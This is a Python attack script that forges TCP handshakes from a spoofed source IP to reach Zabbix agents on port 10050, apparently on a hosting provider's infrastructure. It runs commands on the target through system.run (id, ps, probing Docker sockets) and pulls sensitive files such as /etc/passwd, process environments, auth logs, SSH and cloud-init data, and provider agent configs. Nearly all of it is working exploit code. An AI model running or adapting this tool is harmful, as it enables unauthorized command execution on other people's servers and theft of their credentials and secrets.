#!/usr/bin/env python3
import json
import os
import random
import socket
import struct
import subprocess
import threading
import time

IFACE = os.environ.get("IFACE", "eth0")
ZBX_SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
ZBX_TARGET_PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
DO_SELFTEST = os.environ.get("DO_SELFTEST", "1") != "0"

SYN = 0x02
ACK = 0x10
PSH = 0x08
RST = 0x04
FIN = 0x01


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) | data[i + 1]
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def build_tcp_ip(src_ip, dst_ip, sport, dport, seq, ack, flags, payload=b"", options=b"", window=65535):
    src = socket.inet_aton(src_ip)
    dst = socket.inet_aton(dst_ip)
    offset_words = 5 + len(options) // 4
    tcp_header = struct.pack(
        "!HHIIBBHHH",
        sport,
        dport,
        seq & 0xFFFFFFFF,
        ack & 0xFFFFFFFF,
        offset_words << 4,
        flags,
        window,
        0,
        0,
    ) + options
    tcp_segment = tcp_header + payload
    pseudo = src + dst + struct.pack("!BBH", 0, 6, len(tcp_segment))
    tcp_checksum = checksum(pseudo + tcp_segment)
    tcp_header = struct.pack(
        "!HHIIBBHHH",
        sport,
        dport,
        seq & 0xFFFFFFFF,
        ack & 0xFFFFFFFF,
        offset_words << 4,
        flags,
        window,
        tcp_checksum,
        0,
    ) + options
    tcp_segment = tcp_header + payload
    total_len = 20 + len(tcp_segment)
    ip_header = struct.pack(
        "!BBHHHBBH4s4s",
        0x45,
        0,
        total_len,
        random.randint(0, 0xFFFF),
        0x4000,
        64,
        6,
        0,
        src,
        dst,
    )
    ip_checksum = checksum(ip_header)
    ip_header = ip_header[:10] + struct.pack("!H", ip_checksum) + ip_header[12:]
    return ip_header + tcp_segment


def parse_eth_ip_tcp(frame):
    if len(frame) < 34:
        return None
    if struct.unpack("!H", frame[12:14])[0] != 0x0800:
        return None
    ip = frame[14:]
    ihl = (ip[0] & 0x0F) * 4
    if len(ip) < ihl + 20 or ip[9] != 6:
        return None
    src_ip = socket.inet_ntoa(ip[12:16])
    dst_ip = socket.inet_ntoa(ip[16:20])
    tcp = ip[ihl:]
    if len(tcp) < 20:
        return None
    sport, dport, seq, ack, off_flags = struct.unpack("!HHIIH", tcp[:14])
    doff = (off_flags >> 12) * 4
    flags = off_flags & 0x3F
    payload = tcp[doff:] if len(tcp) >= doff else b""
    return {
        "src_ip": src_ip,
        "dst_ip": dst_ip,
        "sport": sport,
        "dport": dport,
        "seq": seq,
        "ack": ack,
        "flags": flags,
        "payload": payload,
        "len": len(payload),
    }


def get_iface_ipv4(iface):
    out = subprocess.check_output(["ip", "-o", "-4", "addr", "show", "dev", iface], text=True)
    for line in out.splitlines():
        parts = line.split()
        if "inet" in parts:
            return parts[parts.index("inet") + 1].split("/")[0]
    raise RuntimeError(f"no IPv4 address on {iface}")


class RawTCPClient:
    def __init__(self, iface, own_ip):
        self.iface = iface
        self.own_ip = own_ip
        self.raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        self.raw.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        self.sniff = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        self.sniff.bind((iface, 0))
        self.sniff.settimeout(0.05)

    def close(self):
        for s in (self.raw, self.sniff):
            try:
                s.close()
            except Exception:
                pass

    def send_ip(self, packet, dst_ip):
        self.raw.sendto(packet, (dst_ip, 0))

    def flush_sniffer(self):
        while True:
            try:
                self.sniff.recvfrom(65535)
            except socket.timeout:
                return
            except Exception:
                return

    def exchange(self, src_ip, src_port, dst_ip, dst_port, payload, expect_zabbix=True, handshake_timeout=1.0, response_timeout=2.0):
        self.flush_sniffer()
        client_isn = random.getrandbits(32)
        syn = build_tcp_ip(
            src_ip,
            dst_ip,
            src_port,
            dst_port,
            client_isn,
            0,
            SYN,
            options=b"\x02\x04\x05\xb4",
        )
        t0 = time.time()
        self.send_ip(syn, dst_ip)
        synack = None
        remote_rst_while_handshake = False
        while time.time() - t0 < handshake_timeout:
            try:
                frame, _ = self.sniff.recvfrom(65535)
            except socket.timeout:
                continue
            p = parse_eth_ip_tcp(frame)
            if not p:
                continue
            if p["src_ip"] == src_ip and p["dst_ip"] == self.own_ip and p["dport"] == dst_port and (p["flags"] & RST):
                remote_rst_while_handshake = True
            if (
                p["src_ip"] == dst_ip
                and p["dst_ip"] == src_ip
                and p["sport"] == dst_port
                and p["dport"] == src_port
                and (p["flags"] & (SYN | ACK)) == (SYN | ACK)
            ):
                synack = p
                break
        if not synack:
            return {
                "status": "no_synack",
                "remote_rst": remote_rst_while_handshake,
                "elapsed": time.time() - t0,
            }

        server_isn = synack["seq"]
        ack_plus_data = build_tcp_ip(
            src_ip,
            dst_ip,
            src_port,
            dst_port,
            client_isn + 1,
            server_isn + 1,
            ACK | PSH,
            payload,
        )
        self.send_ip(ack_plus_data, dst_ip)
        request_sent_at = time.time()
        base_seq = (server_isn + 1) & 0xFFFFFFFF
        segments = {}
        remote_rst = False
        local_rst = False
        first_data_at = None
        response_complete = False

        while time.time() - request_sent_at < response_timeout:
            try:
                frame, _ = self.sniff.recvfrom(65535)
            except socket.timeout:
                continue
            p = parse_eth_ip_tcp(frame)
            if not p:
                continue
            if p["src_ip"] == src_ip and p["dst_ip"] == self.own_ip and p["dport"] == dst_port and (p["flags"] & RST):
                remote_rst = True
                continue
            if not (
                p["src_ip"] == dst_ip
                and p["dst_ip"] == src_ip
                and p["sport"] == dst_port
                and p["dport"] == src_port
            ):
                continue
            if p["flags"] & RST:
                local_rst = True
                continue
            if p["len"]:
                if first_data_at is None:
                    first_data_at = time.time() - request_sent_at
                offset = (p["seq"] - base_seq) & 0xFFFFFFFF
                if offset < (1 << 31):
                    segments[offset] = p["payload"]
                received = bytearray()
                cursor = 0
                while cursor in segments:
                    received.extend(segments[cursor])
                    cursor += len(segments[cursor])
                ack_pkt = build_tcp_ip(
                    src_ip,
                    dst_ip,
                    src_port,
                    dst_port,
                    client_isn + 1 + len(payload),
                    (base_seq + len(received)) & 0xFFFFFFFF,
                    ACK,
                    b"",
                )
                self.send_ip(ack_pkt, dst_ip)
                if expect_zabbix:
                    if len(received) >= 13 and bytes(received[:5]) == b"ZBXD\x01":
                        declared = struct.unpack("<Q", bytes(received[5:13]))[0]
                        if len(received) >= 13 + declared:
                            response_complete = True
                            break
                else:
                    if len(received) > 0:
                        response_complete = True
                        break
        received = bytearray()
        cursor = 0
        while cursor in segments:
            received.extend(segments[cursor])
            cursor += len(segments[cursor])
        return {
            "status": "ok" if response_complete else ("data_incomplete" if received else "no_response"),
            "client_isn": client_isn,
            "server_isn": server_isn,
            "bytes": bytes(received),
            "remote_rst": remote_rst,
            "local_rst": local_rst,
            "first_data_after_s": first_data_at,
            "elapsed": time.time() - t0,
        }


def zbx_payload(key):
    if isinstance(key, str):
        key = key.encode()
    return b"ZBXD\x01" + struct.pack("<Q", len(key)) + key


def parse_zbx_response(raw):
    if not raw.startswith(b"ZBXD\x01") or len(raw) < 13:
        return {"framed": False, "raw_hex": raw[:200].hex(), "raw_text": raw[:500].decode("utf-8", "replace")}
    declared = struct.unpack("<Q", raw[5:13])[0]
    body = raw[13:13 + declared]
    return {
        "framed": True,
        "declared_len": declared,
        "body_len": len(body),
        "body": body.decode("utf-8", "replace"),
    }


def selftest(client):
    host = client.own_ip
    port = 18080
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(1)
    srv.settimeout(5)
    got = {}

    def server_thread():
        try:
            conn, addr = srv.accept()
            got["peer"] = addr
            data = conn.recv(4096)
            got["request"] = data
            conn.sendall(b"SELFTEST_OK")
            time.sleep(0.2)
            conn.close()
        except Exception as e:
            got["error"] = repr(e)

    t = threading.Thread(target=server_thread, daemon=True)
    t.start()
    src_ip = "203.0.113.123"
    src_port = random.randint(20000, 30000)
    res = client.exchange(
        src_ip,
        src_port,
        host,
        port,
        b"SELFTEST_REQUEST",
        expect_zabbix=False,
        handshake_timeout=1.0,
        response_timeout=1.5,
    )
    t.join(timeout=1.0)
    try:
        srv.close()
    except Exception:
        pass
    res["server_got"] = {
        "peer": got.get("peer"),
        "request": (got.get("request") or b"").decode("utf-8", "replace"),
        "error": got.get("error"),
    }
    res["body_hex"] = res.get("bytes", b"").hex()
    res["body_text"] = res.get("bytes", b"").decode("utf-8", "replace")
    res.pop("bytes", None)
    return res


def zabbix_query(client, src_ip, target_ip, port, key, retries=2, response_timeout=2.0):
    last = None
    for attempt in range(1, retries + 1):
        src_port = random.randint(20000, 30000)
        res = client.exchange(
            src_ip,
            src_port,
            target_ip,
            port,
            zbx_payload(key),
            expect_zabbix=True,
            handshake_timeout=1.0,
            response_timeout=response_timeout,
        )
        raw = res.pop("bytes", b"")
        parsed = parse_zbx_response(raw) if raw else {}
        last = {
            "key": key,
            "attempt": attempt,
            "src_port": src_port,
            "exchange": res,
            "response": parsed,
        }
        if res.get("status") == "ok":
            return last
        time.sleep(0.1)
    return last


def main():
    print("=== ZBX_SPOOF_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    print("IFACE", IFACE)
    print("HOSTNAME", socket.gethostname())
    print("ID", subprocess.getoutput("id"))
    print("CAPS", subprocess.getoutput("grep -E '^(CapInh|CapPrm|CapEff|CapBnd|NoNewPrivs|Seccomp)' /proc/self/status"))
    print("IP_LINK", subprocess.getoutput("ip -o link"))
    print("IP_ADDR", subprocess.getoutput("ip -o addr"))
    print("IP_ROUTE", subprocess.getoutput("ip route"))
    print("RP_FILTER_ALL", subprocess.getoutput("cat /proc/sys/net/ipv4/conf/all/rp_filter 2>&1"))
    print("RP_FILTER_ETH0", subprocess.getoutput(f"cat /proc/sys/net/ipv4/conf/{IFACE}/rp_filter 2>&1"))
    print("IP_FORWARD", subprocess.getoutput("cat /proc/sys/net/ipv4/ip_forward 2>&1"))

    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    print("OWN_IP", own_ip)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("ZBX_SRC_IP", ZBX_SRC_IP)
    print("ZBX_TARGET", f"{target_ip}:{ZBX_TARGET_PORT}")

    client = RawTCPClient(IFACE, own_ip)
    try:
        if DO_SELFTEST:
            st = selftest(client)
            print("SELFTEST", json.dumps(st, ensure_ascii=False))

        keys = [
            "agent.ping",
            "agent.version",
            "system.uname",
            "vfs.file.contents[/etc/hostname]",
            "vfs.file.contents[/etc/os-release]",
            "vfs.file.contents[/proc/self/status]",
            "vfs.file.contents[/etc/zabbix/zabbix_agentd.conf]",
            "vfs.file.contents[/proc/1/cmdline]",
            "system.run[true]",
            "system.run[id]",
        ]
        successful = False
        system_run_ok = False
        for key in keys:
            r = zabbix_query(client, ZBX_SRC_IP, target_ip, ZBX_TARGET_PORT, key, retries=2 if not successful else 1)
            body = (r.get("response") or {}).get("body")
            if isinstance(body, str) and len(body) > 2000:
                r["response"]["body"] = body[:2000] + f"...<truncated total={len(body)}>"
            print("ZBX_RESULT", json.dumps(r, ensure_ascii=False))
            if (r.get("response") or {}).get("framed") and r.get("exchange", {}).get("status") == "ok":
                successful = True
            if key == "system.run[true]":
                system_run_ok = bool(isinstance(body, str) and body and "ZBX_NOTSUPPORTED" not in body)

        if successful and system_run_ok:
            # If system.run is usable, prove host command execution via /tmp artifacts.
            commands = [
                ("system.run[id > /tmp/zbx_id.txt]", "/tmp/zbx_id.txt"),
                ("system.run[hostname > /tmp/zbx_host.txt]", "/tmp/zbx_host.txt"),
                ("system.run[cat /sys/class/dmi/id/product_uuid > /tmp/zbx_dmi.txt]", "/tmp/zbx_dmi.txt"),
                ("system.run[ps auxww > /tmp/zbx_ps.txt]", "/tmp/zbx_ps.txt"),
                ("system.run[ls -la /run/docker.sock /var/run/docker.sock /run/containerd/containerd.sock > /tmp/zbx_socks.txt 2>&1]", "/tmp/zbx_socks.txt"),
            ]
            for cmd_key, path in commands:
                r1 = zabbix_query(client, ZBX_SRC_IP, target_ip, ZBX_TARGET_PORT, cmd_key, retries=1)
                print("ZBX_RUN", json.dumps(r1, ensure_ascii=False))
                r2 = zabbix_query(client, ZBX_SRC_IP, target_ip, ZBX_TARGET_PORT, f"vfs.file.contents[{path}]", retries=1)
                body = (r2.get("response") or {}).get("body")
                if isinstance(body, str) and len(body) > 4000:
                    r2["response"]["body"] = body[:4000] + f"...<truncated total={len(body)}>"
                print("ZBX_ARTIFACT", json.dumps(r2, ensure_ascii=False))
            # Cleanup benign temp files.
            zabbix_query(
                client,
                ZBX_SRC_IP,
                target_ip,
                ZBX_TARGET_PORT,
                "system.run[rm -f /tmp/zbx_id.txt /tmp/zbx_host.txt /tmp/zbx_dmi.txt /tmp/zbx_ps.txt /tmp/zbx_socks.txt]",
                retries=1,
            )

        if successful:
            explore_keys = [
                "system.list",
                "proc.get",
                "proc.get[.*,.*,.*,.*,full]",
                "vfs.fs.discovery",
                "vfs.dir.get[/etc,,,,,0]",
                "vfs.dir.get[/etc/systemd/system,,,,,0]",
                "vfs.dir.get[/etc/systemd/system/multi-user.target.wants,,,,,0]",
                "vfs.dir.get[/etc/cron.d,,,,,0]",
                "vfs.dir.get[/opt,,,,,0]",
                "vfs.dir.get[/var/lib,,,,,0]",
                "vfs.dir.get[/var/lib/cloud/instance,,,,,0]",
                "vfs.dir.get[/var/lib/docker/rootfs/overlayfs,,,,,0]",
                "vfs.dir.get[/run,,,,,0]",
                "vfs.dir.get[/var/log,,,,,0]",
                "vfs.dir.get[/proc,,,,,0]",
                "vfs.dir.get[/home,,,,,0]",
                "vfs.dir.count[/etc]",
                "vfs.file.contents[/etc/passwd]",
                "vfs.file.contents[/etc/group]",
                "vfs.file.contents[/etc/hosts]",
                "vfs.file.contents[/etc/resolv.conf]",
                "vfs.file.contents[/proc/self/environ]",
                "vfs.file.contents[/proc/1/environ]",
                "vfs.file.contents[/proc/mounts]",
                "vfs.file.contents[/proc/net/tcp]",
                "vfs.file.contents[/proc/net/unix]",
                "vfs.file.contents[/etc/systemd/system/zabbix-agent.service]",
                "vfs.file.contents[/lib/systemd/system/zabbix-agent.service]",
                "vfs.file.contents[/etc/systemd/system/docker.service]",
                "vfs.file.contents[/lib/systemd/system/docker.service]",
                "vfs.file.contents[/etc/docker/daemon.json]",
                "vfs.file.contents[/etc/containerd/config.toml]",
                "vfs.file.contents[/etc/ssh/sshd_config]",
                "vfs.file.contents[/etc/crontab]",
                "vfs.file.contents[/etc/cloud/cloud.cfg]",
                "vfs.file.contents[/var/log/cloud-init-output.log]",
                "vfs.file.contents[/var/log/cloud-init.log]",
                "vfs.file.contents[/var/log/auth.log]",
                "vfs.file.contents[/var/log/syslog]",
                "vfs.file.contents[/var/lib/cloud/instance/user-data.txt]",
                "vfs.file.contents[/var/lib/cloud/instance/meta-data.json]",
                "vfs.file.contents[/etc/netplan/50-cloud-init.yaml]",
                "vfs.file.contents[/etc/ssh/sshd_config.d/60-cloudimg-settings.conf]",
                "vfs.file.contents[/etc/ansible/hosts]",
                "vfs.file.contents[/etc/timeweb/timeweb-agent.conf]",
                "vfs.file.contents[/etc/zabbix/zabbix_agentd.conf.d/timeweb.conf]",
                "vfs.file.contents[/etc/zabbix/timeweb.conf]",
            ]
            for key in explore_keys:
                timeout = 5.0 if key.startswith(("proc.get", "system.list", "vfs.fs.discovery", "vfs.dir")) else 2.0
                r = zabbix_query(client, ZBX_SRC_IP, target_ip, ZBX_TARGET_PORT, key, retries=1, response_timeout=timeout)
                body = (r.get("response") or {}).get("body")
                if isinstance(body, str):
                    limit = 12000 if key.startswith(("proc.get", "system.list", "vfs.fs.discovery", "vfs.dir")) else 4000
                    if len(body) > limit:
                        r["response"]["body"] = body[:limit] + f"...<truncated total={len(body)}>"
                print("ZBX_EXPLORE", json.dumps(r, ensure_ascii=False))

            dir_tests = [
                "vfs.dir.get[/etc/docker]",
                "vfs.dir.get[/etc/docker,.*,^$,all,,0]",
                "vfs.dir.get[/etc/docker,.*,^$,all,sock,0]",
                "vfs.dir.get[/etc/cron.d]",
                "vfs.dir.get[/etc/cron.d,.*,^$,all,,0]",
                "vfs.dir.get[/etc/zabbix]",
                "vfs.dir.get[/etc/zabbix,.*,^$,all,,0]",
                "vfs.dir.get[/etc,.*,^$,all,,0]",
                "vfs.dir.get[/etc,.*,^$,file,,0]",
                "vfs.dir.get[/etc,.*,^$,dir,,0]",
                "vfs.dir.get[/proc,.*,^$,dir,,0]",
                "vfs.dir.get[/proc,^[0-9]+$,^$,dir,,0]",
                "vfs.dir.get[/var/log,.*,^$,file,,0]",
            ]
            for key in dir_tests:
                r = zabbix_query(client, ZBX_SRC_IP, target_ip, ZBX_TARGET_PORT, key, retries=1, response_timeout=5.0)
                body = (r.get("response") or {}).get("body")
                if isinstance(body, str) and len(body) > 12000:
                    r["response"]["body"] = body[:12000] + f"...<truncated total={len(body)}>"
                print("ZBX_DIRTEST", json.dumps(r, ensure_ascii=False))
        print("=== ZBX_SPOOF_DONE ===")
    finally:
        client.close()


if __name__ == "__main__":
    main()
